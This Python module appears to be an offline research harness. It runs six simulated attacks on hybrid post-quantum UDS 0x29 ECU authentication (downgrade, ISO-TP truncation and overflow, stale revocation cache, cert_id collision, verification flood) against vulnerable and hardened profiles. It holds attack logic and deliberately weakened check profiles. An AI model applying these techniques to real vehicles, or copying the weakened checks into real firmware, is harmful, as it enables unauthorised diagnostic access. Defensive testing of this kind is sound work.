"""Attack PoCs against hybrid UDS 0x29 implementations (all offline, defensive research).

Attacks (each runs against a vulnerable ECU profile that flips exactly one check, then
against the hardened ECU):

A. PQC-to-classical downgrade (MITM strips hybrid algorithms; classical cert accepted)
B. ISO-TP truncation of a hybrid certificate over Classic CAN (4095 B limit) → classical fallback
C. ISO-TP receive-buffer overflow (CAN-FD 4.3 KB message into a 2 KB ECU buffer) → truncated cert
D. Stale certificate cache after a revocation-epoch bump → revoked tester still authenticates
E. 32-bit cert_id collision against the certificate cache → rogue cert gets a cached role
F. PQC verification flood (valid ECDSA leg + garbage ML-DSA leg) → ECU queue DoS
"""

from __future__ import annotations

import time
from dataclasses import dataclass, field
from typing import Any

from . import constants as C
from .bus import (
    CAN_FD_2M,
    CLASSIC_CAN_500K,
    EcuBufferOverflow,
    EcuReassembler,
    IsotpPayloadTooLarge,
    isotp_decode,
    isotp_encode,
)
from .crypto import (
    HybridCert,
    LabPQC,
    TesterIdentity,
    cert_hash_bytes,
    sign_proof_of_ownership,
)
from .pki import CertificateCache
from .protocol import (
    HARDENED,
    VULN_ALLOW_DOWNGRADE,
    VULN_CACHE_NO_EPOCH,
    VULN_CACHE_NO_HASH_BIND,
    VULN_TRUNCATED_FALLBACK,
    EcuPolicy,
    PqcUds29Ecu,
    Trace,
    authenticate_tester,
    build_proof_request,
    build_verify_cert_request,
    nrc_response,
    parse_challenge,
    parse_negative,
)
from .sim import FloodResult, simulate_verify_flood


@dataclass
class AttackResult:
    attack: str
    title: str
    description: str
    vulnerable: dict[str, Any]
    hardened: dict[str, Any]
    vulnerable_trace: list[dict[str, Any]] = field(default_factory=list)
    hardened_trace: list[dict[str, Any]] = field(default_factory=list)
    notes: str = ""

    @property
    def succeeded_vulnerable(self) -> bool:
        return bool(self.vulnerable.get("attack_succeeded"))

    @property
    def blocked_hardened(self) -> bool:
        return not bool(self.hardened.get("attack_succeeded"))


def _new_ecu(lab: LabPQC, policy: EcuPolicy, trace: Trace, cache: CertificateCache | None = None) -> PqcUds29Ecu:
    ecu = PqcUds29Ecu(lab, policy, cache=cache)
    ecu.bind_trace(trace)
    return ecu


# ---------------------------------------------------------------------------
# A. PQC → classical downgrade
# ---------------------------------------------------------------------------


def attack_downgrade(lab: LabPQC) -> AttackResult:
    classical = lab.issue_identity("Legacy Diagnostic Laptop 04", role="OEM_ENGINEER", dsa=None)
    hybrid = lab.issue_identity("MITM Hybrid Tester Reference", role="OEM_ENGINEER", dsa="ML-DSA-44")

    def run(policy: EcuPolicy, label: str) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        trace = Trace()
        ecu = _new_ecu(lab, policy, trace)
        cfg = ecu.handle_configuration()  # returns hybrid-capable algs (or classical for vuln)
        # MITM rewrites the ECU's 0x08 response, stripping PQC algorithm entries
        trace.emit(
            "mitm",
            "mitm.config_rewritten",
            original_algs=[C.ALG_ID_HYBRID_44, C.ALG_ID_HYBRID_65],
            rewritten_algs=[C.ALG_ID_CLASSICAL],
        )
        trace.emit("tester", "tester.negotiation_observed", algs=[C.ALG_ID_CLASSICAL], pqc_available=False)
        # A policy-compliant tester therefore presents its legacy classical certificate
        res = authenticate_tester(ecu, classical, trace)
        out = {
            "attack_succeeded": bool(res.get("authenticated")) and res.get("role") == "OEM_ENGINEER",
            "authenticated": bool(res.get("authenticated")),
            "role": res.get("role"),
            "stage": res.get("stage"),
            "nrc": res.get("nrc"),
            "session_algo": ecu.session_algo if res.get("authenticated") else None,
            "algorithmic_security": "classical ECDSA P-256 (quantum-vulnerable)"
            if res.get("authenticated") else "blocked",
        }
        return out, trace.to_dicts()

    vuln_out, vuln_trace = run(VULN_ALLOW_DOWNGRADE, "vuln")
    hard_out, hard_trace = run(HARDENED, "hardened")
    return AttackResult(
        attack="downgrade",
        title="PQC-to-classical downgrade (MITM strips hybrid algs)",
        description="MITM removes ML-DSA entries from 0x29 0x08 and a classical-only certificate is presented.",
        vulnerable=vuln_out,
        hardened=hard_out,
        vulnerable_trace=vuln_trace,
        hardened_trace=hard_trace,
        notes="Hardened answer: NRC 0x55 certificateVerificationFailed-invalidContent.",
    )


# ---------------------------------------------------------------------------
# B / C helpers: truncated certificate → classical fallback
# ---------------------------------------------------------------------------


def _classical_hash_from_hybrid_cert(cert: HybridCert) -> bytes:
    blob = cert.to_bytes()
    der_len = int.from_bytes(blob[1:3], "big")
    der = blob[3:3 + der_len]
    return cert_hash_bytes(der, None, b"", b"")


def _feed_payload(ecu: PqcUds29Ecu, payload: bytes, identity: TesterIdentity) -> dict[str, Any]:
    """Feed an (already reassembled, possibly truncated) UDS payload to the ECU."""
    resp = ecu.handle_verify_certificate(payload)
    nrc = parse_negative(resp)
    if nrc is not None:
        return {"attack_succeeded": False, "authenticated": False, "stage": "verify_cert", "nrc": nrc}
    challenge = parse_challenge(resp)
    if challenge is None:
        return {"attack_succeeded": False, "authenticated": False, "stage": "verify_cert",
                "nrc": parse_negative(resp)}
    # The attacker knows the vulnerable ECU hashes only the classical DER prefix in fallback.
    classical_hash = _classical_hash_from_hybrid_cert(identity.cert)
    proof = sign_proof_of_ownership(identity, challenge, classical_hash, include_pqc=False)
    resp2 = ecu.handle_proof_of_ownership(build_proof_request(proof))
    nrc2 = parse_negative(resp2)
    if nrc2 is not None:
        return {"attack_succeeded": False, "authenticated": False, "stage": "proof_of_ownership", "nrc": nrc2}
    return {
        "attack_succeeded": ecu.authenticated_role == identity.role,
        "authenticated": True,
        "role": ecu.authenticated_role,
        "stage": "complete",
        "session_algo": ecu.session_algo,
    }


def attack_truncated_cert(lab: LabPQC) -> AttackResult:
    identity = lab.issue_identity("OEM Engineering Tester 01", role="OEM_ENGINEER", dsa="ML-DSA-44")
    full_req = build_verify_cert_request(identity.cert.to_bytes())
    profile = CLASSIC_CAN_500K

    # Full hybrid request does not fit Classic CAN ISO-TP (4095 B)
    overflowed = False
    try:
        isotp_encode(full_req, profile)
    except IsotpPayloadTooLarge:
        overflowed = True
    assert overflowed, "hybrid certificate unexpectedly fits Classic CAN"

    truncated = full_req[: profile.isotp_max_payload]  # 4095 B
    frames = isotp_encode(truncated, profile)
    reassembled = isotp_decode(frames, profile)

    def run(policy: EcuPolicy) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        trace = Trace()
        ecu = _new_ecu(lab, policy, trace)
        trace.emit(
            "transport",
            "transport.isotp.truncated",
            original_bytes=len(full_req),
            sent_bytes=len(truncated),
            iso_tp_limit=profile.isotp_max_payload,
        )
        out = _feed_payload(ecu, reassembled, identity)
        out["full_request_bytes"] = len(full_req)
        out["truncated_bytes"] = len(truncated)
        out["iso_tp_limit"] = profile.isotp_max_payload
        return out, trace.to_dicts()

    vuln_out, vuln_trace = run(VULN_TRUNCATED_FALLBACK)
    hard_out, hard_trace = run(HARDENED)
    return AttackResult(
        attack="truncated-cert",
        title="Classic CAN ISO-TP truncation of a hybrid certificate",
        description=(
            f"Hybrid ECDSA+ML-DSA-44 verifyCertificate request is {len(full_req)} B > 4095 B ISO-TP limit; "
            f"the truncated {len(truncated)} B payload drops the ML-DSA signature tail and the vulnerable ECU "
            "falls back to the classical DER prefix."
        ),
        vulnerable=vuln_out,
        hardened=hard_out,
        vulnerable_trace=vuln_trace,
        hardened_trace=hard_trace,
        notes="Hardened answer: NRC 0x13 incorrectMessageLengthOrInvalidFormat (strict TLV length == received).",
    )


def attack_isotp_buffer_overflow(lab: LabPQC, ecu_buffer_bytes: int = 2048) -> AttackResult:
    identity = lab.issue_identity("OEM Engineering Tester 01", role="OEM_ENGINEER", dsa="ML-DSA-44")
    full_req = build_verify_cert_request(identity.cert.to_bytes())
    profile = CAN_FD_2M
    frames = isotp_encode(full_req, profile)  # CAN-FD ISO-TP supports >4095 B natively
    declared = len(full_req) - 5

    def run(policy: EcuPolicy) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        trace = Trace()
        ecu = _new_ecu(lab, policy, trace)
        reasm = EcuReassembler(profile, buffer_bytes=ecu_buffer_bytes, strict=policy.strict_tlv_length)
        try:
            payload = reasm.accept(frames)
        except (EcuBufferOverflow, IsotpPayloadTooLarge, Exception) as exc:
            if isinstance(exc, IsotpPayloadTooLarge):
                raise
            trace.emit(
                "transport",
                "transport.rx_overflow",
                declared=declared,
                buffer=ecu_buffer_bytes,
                blocked=True,
                transport="CAN-FD 2M",
            )
            return {
                "attack_succeeded": False,
                "authenticated": False,
                "stage": "transport",
                "nrc": C.NRC_INCORRECT_MESSAGE_LENGTH,
                "error": type(exc).__name__,
                "declared_bytes": declared,
                "buffer_bytes": ecu_buffer_bytes,
                "delivered_bytes": 0,
            }, trace.to_dicts()
        trace.emit(
            "transport",
            "transport.rx_overflow",
            declared=declared,
            buffer=ecu_buffer_bytes,
            blocked=False,
            transport="CAN-FD 2M",
        )
        out = _feed_payload(ecu, payload, identity)
        out["declared_bytes"] = declared
        out["buffer_bytes"] = ecu_buffer_bytes
        out["delivered_bytes"] = len(payload)
        return out, trace.to_dicts()

    vuln_out, vuln_trace = run(VULN_TRUNCATED_FALLBACK)
    hard_out, hard_trace = run(HARDENED)
    return AttackResult(
        attack="isotp-overflow",
        title="ISO-TP receive-buffer overflow → truncated PQC certificate",
        description=(
            f"A valid CAN-FD ISO-TP message of {len(full_req)} B is sent to an ECU with a "
            f"{ecu_buffer_bytes} B diagnostic receive buffer. The naive receiver silently truncates and "
            "hands the partial certificate to the UDS parser."
        ),
        vulnerable=vuln_out,
        hardened=hard_out,
        vulnerable_trace=vuln_trace,
        hardened_trace=hard_trace,
        notes="Hardened receiver rejects declared length > buffer before copying (EcuBufferOverflow → NRC 0x13).",
    )


# ---------------------------------------------------------------------------
# D. Stale certificate cache (revocation epoch not checked)
# ---------------------------------------------------------------------------


def attack_cache_stale_revoked(lab: LabPQC) -> AttackResult:
    identity = lab.issue_identity("Field Service Laptop 09", role="OEM_ENGINEER", dsa="ML-DSA-44")

    def run(policy: EcuPolicy) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        trace = Trace()
        cache = CertificateCache(revocation_epoch=1)
        cache.provision(identity.cert, now=time.time())
        ecu = _new_ecu(lab, policy, trace, cache=cache)
        # 1) legitimate authentication through the cache reference (establishes baseline)
        base = authenticate_tester(ecu, identity, trace, use_cache_ref=True)
        # 2) CRL epoch advances and this certificate is revoked; the cache entry is left stale
        ecu.revoked_cert_ids.add(identity.cert.cert_id)
        ecu.advance_epoch_without_invalidation(2)
        # 3) the compromised laptop tries again with the same cache reference
        again = authenticate_tester(ecu, identity, trace, use_cache_ref=True)
        out = {
            "attack_succeeded": bool(again.get("authenticated")) and again.get("role") == "OEM_ENGINEER",
            "authenticated": bool(again.get("authenticated")),
            "role": again.get("role"),
            "stage": again.get("stage"),
            "nrc": again.get("nrc"),
            "baseline_ok": bool(base.get("authenticated")),
            "entry_epoch": 1,
            "current_epoch": 2,
        }
        return out, trace.to_dicts()

    vuln_out, vuln_trace = run(VULN_CACHE_NO_EPOCH)
    hard_out, hard_trace = run(HARDENED)
    return AttackResult(
        attack="stale-cache",
        title="Stale certificate cache after revocation epoch bump",
        description="A cached (pre-provisioned) certificate stays usable after the CRL epoch advances.",
        vulnerable=vuln_out,
        hardened=hard_out,
        vulnerable_trace=vuln_trace,
        hardened_trace=hard_trace,
        notes="Hardened answer: stale epoch → NRC 0x57 invalidCertificate; full re-validation hits CRL.",
    )


# ---------------------------------------------------------------------------
# E. 32-bit cert_id collision against the cache
# ---------------------------------------------------------------------------


def attack_cache_id_collision(lab: LabPQC) -> AttackResult:
    victim = lab.issue_identity("OEM Engineering Tester 01", role="OEM_ENGINEER", dsa="ML-DSA-44")
    attacker = lab.issue_identity("Rogue Test Bench", role="SUPPLIER_TEST", dsa="ML-DSA-44", rogue=True)
    # Simulate a 32-bit cert_id collision (2^32 preimage work on the truncated id).
    victim.cert.cert_id = attacker.cert.cert_id

    def run(policy: EcuPolicy) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        trace = Trace()
        cache = CertificateCache(revocation_epoch=1)
        cache.provision(victim.cert, now=time.time())   # trusted OEM_ENGINEER entry
        ecu = _new_ecu(lab, policy, trace, cache=cache)
        res = authenticate_tester(ecu, attacker, trace, use_cache_ref=False)
        out = {
            "attack_succeeded": bool(res.get("authenticated")) and res.get("role") == "OEM_ENGINEER",
            "authenticated": bool(res.get("authenticated")),
            "role": res.get("role"),
            "stage": res.get("stage"),
            "nrc": res.get("nrc"),
            "collided_cert_id": attacker.cert.cert_id.hex(),
            "attacker_issuer": "Rogue Diagnostics CA (not pinned)",
        }
        return out, trace.to_dicts()

    vuln_out, vuln_trace = run(VULN_CACHE_NO_HASH_BIND)
    hard_out, hard_trace = run(HARDENED)
    return AttackResult(
        attack="cache-id-collision",
        title="32-bit cert_id cache collision → cached OEM role granted",
        description=(
            "A rogue certificate whose 32-bit cert_id collides with a cached OEM entry hits the cache; "
            "the vulnerable ECU trusts the cached role after matching only the truncated id."
        ),
        vulnerable=vuln_out,
        hardened=hard_out,
        vulnerable_trace=vuln_trace,
        hardened_trace=hard_trace,
        notes="Hardened: full SHA-256 hash binding mismatch → fall back to chain validation → NRC 0x52.",
    )


# ---------------------------------------------------------------------------
# F. PQC verification flood (CPU / queue exhaustion)
# ---------------------------------------------------------------------------


def attack_pqc_verify_flood(
    lab: LabPQC | None = None,
    transport_key: str = "doip",
    duration_s: float = 10.0,
    legit_arrival_s: float = 2.0,
) -> AttackResult:
    vuln = simulate_verify_flood(
        transport_key=transport_key,
        rate_limit=False,
        duration_s=duration_s,
        legit_arrival_s=legit_arrival_s,
    )
    hard = simulate_verify_flood(
        transport_key=transport_key,
        rate_limit=True,
        duration_s=duration_s,
        legit_arrival_s=legit_arrival_s,
    )

    def to_out(fl: FloodResult) -> dict[str, Any]:
        return {
            "attack_succeeded": not fl.legit_within_deadline,
            "legit_within_deadline": fl.legit_within_deadline,
            "legit_wait_ms": round(fl.legit_wait_ms, 1),
            "legit_complete_ms": round(fl.legit_complete_ms, 1),
            "p2_deadline_ms": fl.p2_deadline_ms,
            "attacker_offered_requests": fl.offered_requests,
            "attacker_serviced_requests": fl.serviced_requests,
            "attacker_service_ms": round(fl.attacker_service_ms, 1),
            "queue_backlog_ms_at_legit": round(fl.queue_backlog_ms_at_legit, 1),
            "transport": fl.transport,
            "rate_limit": fl.rate_limit,
        }

    # Trace for the IDS demonstration: failing full PQC verifications in ~2 s
    def build_trace(n_failures: int, rate_limited: bool) -> list[dict[str, Any]]:
        tr = Trace()
        tr.emit("ecu", "uds29.config", return_parameter=C.RET_CONFIG_APCE,
                algs=[C.ALG_ID_HYBRID_44, C.ALG_ID_HYBRID_65], advertises_hybrid=True,
                advertises_classical=False)
        for i in range(n_failures):
            tr.t = 0.05 + i * 0.15
            tr.emit(
                "ecu",
                "uds29.poo_failure",
                nrc=C.NRC_OWNERSHIP_VERIFICATION_FAILED,
                reason="ML-DSA PoO signature invalid",
                role="SUPPLIER_TEST",
                algo="ML-DSA-44",
                verify_cost="full",
                container_len=C.hybrid_sig_bytes("ML-DSA-44"),
            )
        if rate_limited:
            tr.t = 0.05 + n_failures * 0.15
            tr.emit("ecu", "uds29.rate_limited", attempts=n_failures, window_s=10.0)
        return tr.to_dicts()

    return AttackResult(
        attack="pqc-verify-flood",
        title="PQC signature verification flood (ECU crypto-queue DoS)",
        description=(
            "Attacker holds a valid low-privilege certificate and sends proofs with a valid classical "
            "ECDSA leg but a garbage ML-DSA signature, forcing a full PQC verification per request. "
            "Over DoIP/Ethernet the 4 KB proofs arrive faster than the ECU can verify them."
        ),
        vulnerable=to_out(vuln),
        hardened=to_out(hard),
        vulnerable_trace=build_trace(12, rate_limited=False),
        hardened_trace=build_trace(4, rate_limited=True),
        notes=(
            "Classical-first gate stops proofs with an invalid ECDSA leg (~0.5 ms instead of ~15 ms); "
            "per-certificate rate limiting bounds a holder of a valid certificate to 5 verifications / 10 s."
        ),
    )


# ---------------------------------------------------------------------------
# Registry
# ---------------------------------------------------------------------------

ATTACK_CASES = (
    ("downgrade", "PQC-to-classical downgrade", attack_downgrade),
    ("truncated-cert", "Classic CAN ISO-TP truncation", attack_truncated_cert),
    ("isotp-overflow", "ISO-TP buffer overflow", attack_isotp_buffer_overflow),
    ("stale-cache", "Stale cache after revocation", attack_cache_stale_revoked),
    ("cache-id-collision", "32-bit cert_id cache collision", attack_cache_id_collision),
    ("pqc-verify-flood", "PQC verification flood DoS", attack_pqc_verify_flood),
)


def run_attack_case(name: str, lab: LabPQC) -> AttackResult:
    for key, _title, fn in ATTACK_CASES:
        if key == name:
            if key == "pqc-verify-flood":
                return fn()
            return fn(lab)
    raise KeyError(f"unknown attack case: {name}")


def run_all_attacks(lab: LabPQC) -> list[AttackResult]:
    results: list[AttackResult] = []
    for key, _title, fn in ATTACK_CASES:
        results.append(fn() if key == "pqc-verify-flood" else fn(lab))
    return results
